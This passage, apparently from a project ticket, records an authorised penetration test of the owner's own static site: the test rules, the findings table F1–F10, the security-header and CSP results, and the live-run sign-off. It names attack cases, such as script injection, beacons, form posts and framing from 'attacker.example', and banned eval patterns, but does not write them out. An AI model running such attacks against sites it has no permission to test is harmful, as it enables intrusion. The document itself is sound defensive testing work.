| 12 | `Server: Vercel` and the headers the host adds | Recorded, not judged. The owner cannot remove a header the host sets, so only a digit in a `server` value, an `x-powered-by` header and a cookie fail |
| 13 | The size of the live run | At most 40 requests from the script and four page loads for each browser, one at a time. A handful of single requests and page loads |
| 14 | A blocker found during the run | The ticket stops and the owner is told before any fix. A High or Medium finding that needs only a change in `src/` or `scripts/` is fixed in this ticket |
| 15 | What counts as a cross-origin fault | Only a reflected `Origin` or `access-control-allow-credentials`. A `*` origin on static files is recorded, not judged, because nothing on the site is private and the host sets it |
| 16 | The per-deployment addresses of row H14 | At most three, the latest in the deploy log, each asked once with GET. They are the owner's own project, and they are the only host besides the site that the live run touches |
| 17 | Clock and accessibility in the new browser suites | The clock is fixed at `2026-12-01T12:00:00` as the other entry suites do, and each of the two injection and policy files calls `a11y.notApplicable` with a reason, because they check hostile text and policy, not accessibility |
| 18 | Policy tests and the guard's request codes | The beacon and the form post (A17, A18) are allowed to raise the guard's `request-method` and `request-body` codes, because they are the attack itself. Every other attack must raise neither |

## Questions for the owner

None stops the build. Each default above stands unless the owner says otherwise.

1. **Typed text on a printed sheet.** A person's own label can read `FICTIONAL`, `[CONFIRMED]` or `Check line` and print in bold in a row label or in the heading of a request block. Marking typed text on paper would need a new word on the sheet, and the rules forbid inventing one without the owner. Do you want one? Default: no change, finding F4 stays Low.
2. **More response headers.** Should `public/vercel.json` also send `X-Content-Type-Options: nosniff`, a `Permissions-Policy` that turns off the camera, microphone, location and payment features, and `Cross-Origin-Opener-Policy: same-origin`? It is a policy change, so it needs the owner's word and is a tier 3 change. Default: no, finding F3 stays Low.
3. **A `<meta>` copy of the policy.** See Reading 5. Default: no, finding F2 stays Low.

## For the tickets after this one

- Ticket 35 waits for this ticket and records its result: its acceptance gains the line `Ticket 37 is done, its Evidence section has no open finding above Low, and the owner has signed it off`, and its Blocked by gains 37.
- Ticket 33's README names the script `pentest:live` beside `audit:live`, and says that the audit commands `vp pm audit` and `vp pm audit --production` are run by hand on the owner's word.
- A later change to the policy, `index.html`, a field, a sheet or the host's configuration repeats the rows of this ticket that it touches.

## Evidence

Filled when the ticket is built. A finding is one row. `Fixed where` is a commit, `accepted` with its reason, or `owner`.

### Seen before the build

Run on 2026-12-01 against a copy of the export served by `scripts/serve-out.ts` at commit 38e3c96, with Playwright's Chromium and WebKit from the local cache, by a scratch script that is not in the repository. Nothing was sent to the demonstration address.

| What was tried | Result |
|---|---|
| Attacks A1 to A24 against the real policy, with the code of the block | Every one was refused in both browsers, except that the prefetch A8 made no request in WebKit at all, with the refusals printed in the table. No `__pwn`, no outline, `document.baseURI` unchanged. In Chromium the blocked script, image, prefetch, preload and stylesheet loads each ended `net::ERR_BLOCKED_BY_CSP` |
| The same attacks with the header removed | A1 to A3, A5, A6, A11, A12, A13 and A15 ran. A4, A7 to A10, A14, A17, A18, A21 and A22 reached the route. A19 navigated. A20 changed the base. In WebKit a prefetch made no request even with no policy |
| One directive loosened at a time | `script-src` let A1 to A3, A5 and A6 run, `style-src` A11 and A12, `connect-src` A13, A14, A15 and A17, `form-action` A18, `base-uri` A20, and `default-src` let A7, A9, A21 and A22 reach. In Chromium A8 reached only with `default-src` or `connect-src` loosened |
| Framing: `http://attacker.example/` with an iframe of the site | Refused in both browsers with the real policy. With `frame-ancestors` removed the frame showed the Start text |
| The nine payloads P01, P02, P03, P12, P26, P22, P23, P19 and P11 typed into the time and the cost label, then the picture and the week sheet preview, in Chromium at 360 pixels wide | No violation, no request, no console message, no horizontal scroll. The label was in the page text. The strip read `<name> · My week sheet`. No status tag was on the default sheet |
| The regular expression of `parseMoney` against 200,000 digits, commas, spaces and dots | Each ran in under 1 millisecond |
| `vp lint` on a scratch copy of the config with `new Function`, `Function(`, `setTimeout('...')`, `setInterval('...')` and `(0, eval)('1')` | Each was reported (`no-implied-eval`, `no-eval`, `no-restricted-globals`) |
| The built `out/` for the strings of B2 to B7 and for outside addresses | No hit. The addresses are the register's links, `siteUrl`, the `www.w3.org` namespaces and `https://react.dev/errors/`. The bundle holds React's own `innerHTML` and `dangerouslySetInnerHTML` names |
| `pnpm-lock.yaml` | 203 resolutions, each with an `integrity` value, none with `requiresBuild`, `tarball` or a git source |

### Findings

| Id | What was tried | Result | Severity | Fixed where |
|---|---|---|---|---|
| F1 | A26: a navigation and a `meta` refresh to another host, with the real policy | Not refused. No directive governs a top-level navigation. Reached only from code the test injects. Typed text cannot create the element | Info | accepted: no browser enforces a navigation directive, and rows I1 to I8, N1 to N3 show no path from typed text |
| F2 | N1 to N3, A27: the document with no `Content-Security-Policy` header | An injected inline script runs without the header. A typed payload still makes no element and runs nothing | Low | owner (question 3) |
| F3 | H1, H2: the response headers of the document and assets | Superseded by 2026-12-09 Batch C hardening (`.scratch/first-build/team/security-audit-2026-12-09/report.md`): `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `Permissions-Policy`, `Cross-Origin-Opener-Policy`, `Cross-Origin-Embedder-Policy`, `Cross-Origin-Resource-Policy`, and 12 CSP directives are now shipped in `scripts/policy.ts` / `public/vercel.json` and verified by `H1`–`H10` and `A1`–`A29` on export; live confirmation awaits `pentest:live` | Info | fixed in 2026-12-09 security audit Batch C; verified on export in `67cc549` |
| F4 | I15, I16: typed text in a bold row label and in the heading of a request block | Typed text is never in a forbidden position. It can read as a site word in a bold label. Positions in `artifacts/pen-test/typed-positions.json` (picture, week-sheet, copy-by-hand) | Low | owner (question 1) |
| F5 | A8 in WebKit | No prefetch request is made with no policy at all, so the policy has nothing to refuse there | Info | accepted: the browser's own behaviour |
| F6 | H6: `GET /vercel.json` and `/VERCEL.JSON` on the live address | Both return `404` on live `2c20074` (verified by `vp run check:deployed` and `vp run pentest:live` `H6`) | Info | fixed in 2026-12-10 `vercel-build.ts`; verified live on `2c20074` |
| F7 | Ticket 02's G19, a Referer on a popup navigation made by script in WebKit | The site never calls `window.open` (banned by Oxlint), and its links carry `target="_blank"`, `rel="noopener noreferrer"` and `referrerpolicy="no-referrer"` (row B8, and ticket 31's row E7 on both browsers) | Info | accepted |
| F8 | B4: email addresses in built `out/` bundles | Three audited public addresses appear legitimately: `dpc.hhsa@sdcounty.ca.gov` (San Diego CalFresh verification email), `eefax@solanocounty.gov` (Solano CalFresh email), and `jack@greensock.com` (GSAP `@license` banner, allowlisted inside the lazy motion chunk only). Every other email shape fails B4 | Info | accepted in `67cc549`; owner signed off 2026-12-11 |
| F9 | I9: invalid payloads in Cash dollar input (`#enter-assets-card`) | Ticket 56's live `Assets so far` card (`src/ui/screens/enter/assets-so-far.ts`) deliberately displays unparsed draft text while editing; React escapes it with zero DOM or sentinel injection across P01–P29, and all error messages and `main output` stay fixed and never echo the payload | Info | accepted: tested by `I9` in `67cc549` |
| F10 | H15: live `GET /_vercel/speed-insights/script.js` on `2c20074` | Verified directly in Vercel dashboard and API (`GET /api/v1/speed-insights/enabled` on `first-week-home`): `{"isEnabled":false,"isLegacyEnabled":false,"hasData":false}`, "No events collected", 0 / 10,000 events, and no Hobby-tier toggle exists because Vercel exposes `/_vercel/speed-insights/script.js` globally from edge cache regardless. `/_vercel/insights/script.js` returns `404`; neither sets a cookie; `out/index.html` and all `out/assets/*` contain zero `_vercel/` references; `audit:live` saw 0 `/_vercel/*` calls; CSP `connect-src 'none'` blocks any beacon | Info | accepted: verified disabled in Vercel API; enforced by `H15` in `bb2e8be` |

### Seen in the 2026-12-11 build (`67cc549` / `2c20074` / `9ae1a25`)

- **Coverage landed in `67cc549` + `9ae1a25`:**
  - `scripts/pen-host-checks.ts` & `scripts/pen-host-checks.test.ts`: rows `U1`–`U12` (`9ae1a25` accepts empty `403` refusal alongside `404` on `H5` because Vercel's edge returns empty `403` with full security headers for `/assets/*.js.map`).
  - `scripts/export-checks.ts`, `scripts/check-export.ts` & `scripts/export-checks.test.ts`: rows `B1`–`B9`.
  - `scripts/source-bans.ts`, `scripts/source-bans.test.ts` & `scripts/planted-violations.test.ts`: rows `S1`–`S6` (per-file `B47`, `T2` allowlist for `e2e/pen-policy.spec.ts`, `S2` dynamic-eval lint proofs).
  - `scripts/supply-chain.test.ts`: rows `D1`–`D6` (offline lockfile, package.json and tracked-tree hygiene).
  - `e2e/pen-host.spec.ts` & `scripts/pen-live.ts`: export rows `H1`–`H10` (28 requests in `artifacts/pen-test/host-requests-export.json`) and live rows `H11`–`H16` (`artifacts/pen-test/host-requests-live.json`, 34 requests under the 40 cap).
  - `e2e/pen-policy.spec.ts` & `e2e/support/policy-attacks.ts`: rows `A1`–`A26`, `A28` (`media-src`), `A29` (`font-src`), `N1`–`N5` (all 12 shipped CSP directives with controls), and live `A27a`–`A27d`.
  - `e2e/pen-injection.spec.ts`, `e2e/support/payloads.ts`, `e2e/support/pen-checks.ts`, `e2e/support/injection-places.ts`: rows `I1`–`I17` plus `I18` (post-12-09 Wren `#wren-question` and Continue `#code-words`), Chromium PDFs (`artifacts/pen-test/i2-*.pdf`, `i3-p01.pdf`, `i4-p01.pdf`), and `artifacts/pen-test/typed-positions.json` (`picture`, `week-sheet`, `copy-by-hand`).
  - `playwright.config.ts`, `scripts/audit-live-checks.test.ts` (`L7`), `package.json` (1 added script `pentest:live` only): rows `X1`–`X7`.
- **Full `vp run check` on `main` (`2c20074`, clean stamp) and `second-build` (`9ae1a25`, 2026-12-11, exit 0, 10/10):**
  - Format & lint/types: 756 files formatted, 690 files lint/type-clean (0 errors, 0 warnings).
  - Unit: 213 files, 3,735 passed, 1 todo, 0 skipped.
  - Export: 32 files, 339,835 B gzip (limit 340,000 B).
  - Chromium: 1,688 passed, 13 skipped; WebKit: 1,638 passed, 63 skipped.
- **Registry audit (`D7`–`D9`, run 2026-12-11 on owner's word `"2. sign-off"`):**
  - `D7`: `vp pm config get registry` → `https://registry.npmjs.org/`; `git ls-files` shows zero `.npmrc` files.
  - `D8`: `vp pm audit --production` → `No known vulnerabilities found` (exit 0).
  - `D9`: `vp pm audit` → `No known vulnerabilities found` (exit 0).
- **Live demonstration run (`vp run pentest:live` on `https://first-week-home.vercel.app/`, build `2c20074`, 2026-12-11, on owner's word):**
  - `A27a`–`A27d`: **8/8 passed** across Chromium and WebKit.
  - `H1`–`H14`: **passed** (34 requests logged in `artifacts/pen-test/host-requests-live.json`, under the 40 cap; `H14` URLs redacted to `https://[redacted-deployment-1..3]`, each returning `302` auth redirect).
  - Recorded live values: `H6` `/vercel.json` `404` & `/VERCEL.JSON` `404`; `H8` `OPTIONS /` `access-control-allow-origin` absent (no reflection); `H10` `Server: Vercel` (no digit, no `x-powered-by`, no cookies); `H11` `Cache-Control: no-store`; `H12` `http://` → `308` to `https://`; `H13` `TLSv1.3`, `authorized: true`, **48 days remaining**, `strict-transport-security: max-age=63072000; includeSubDomains; preload`.
  - `H15` & `H16`: **passed** (`bb2e8be`: `23/23` passed in 18.7s across Chromium & WebKit on live `2c20074`; `/_vercel/insights/script.js` `404`, zero cookies on both endpoints, zero `_vercel/` references in `out/index.html` and all `out/assets/*`, and live `/` + all 3 first-load assets match `out/` byte for byte; Vercel dashboard & API confirmed `isEnabled: false, isLegacyEnabled: false, hasData: false`).
- **Owner sign-off:** Recorded 2026-12-11 (`"2. sign-off"`).

## Comments

Left empty until the ticket is built. The Done note lists: the row ids each test file covers; the output of `vp run check`; the rows that were run on the demonstration address and the commit it served; the audit output; each review finding with its outcome; and the owner's sign-off.

- Deferred 2026-12-03: the owner cut this ticket for now to reach the Dec 10 end ("approved, the cut and record leave as unverified for now. we'll go back to it after we're done with this."). Its acceptance check reads unverified at Gate 3 until it is built.
- Progress 2026-12-11 (`67cc549`): All export and offline penetration-test suites (`U1`–`U12`, `B1`–`B9`, `S1`–`S6`, `D1`–`D6`, `I1`–`I18`, `N1`–`N5`, `A1`–`A26`, `A28`–`A29`, `H1`–`H10`, `X1`–`X5`, `X7`) built, independently audited by a zero-context security reviewer (Round 1 FAIL on 8 blocking findings — all 8 fixed and verified **PASS** in Round 2), and passed full `vp run check` (10/10, unit 3,735, Chromium 1,688, WebKit 1,638, first-load 339,835 B gzip).
- Live run & audit 2026-12-11 (`2c20074` live, `9ae1a25` & `bb2e8be` on `second-build`): `D7`–`D9` passed with 0 vulnerabilities. Verified directly in Vercel dashboard & API that Speed Insights is already disabled on `first-week-home` (`{"isEnabled":false,"isLegacyEnabled":false,"hasData":false}`, 0 events; Hobby tier serves `/_vercel/speed-insights/script.js` globally from edge cache with no toggle). Updated `H15` (`bb2e8be`, verified with full `vp run check` 10/10) to enforce `/_vercel/insights/script.js` `404`, zero cookies on both endpoints, and zero `_vercel/` references across `out/index.html` and all `out/assets/*`. Final `vp run pentest:live` against deployed `2c20074` passed **23/23** (18.7s): `A27a`–`A27d` (8/8 across Chromium & WebKit), `H1`–`H16` (34 requests in `artifacts/pen-test/host-requests-live.json`, `TLSv1.3` / 48 days left / `HSTS max-age=63072000; includeSubDomains; preload`, `Server: Vercel`, `/vercel.json` `404`, 3 per-deployment URLs `302` redacted, `H16` byte-for-byte match). No open finding above Low (only Info + accepted Low `F2`/`F4`). Owner sign-off recorded (`"2. sign-off"`). Marked **done**.
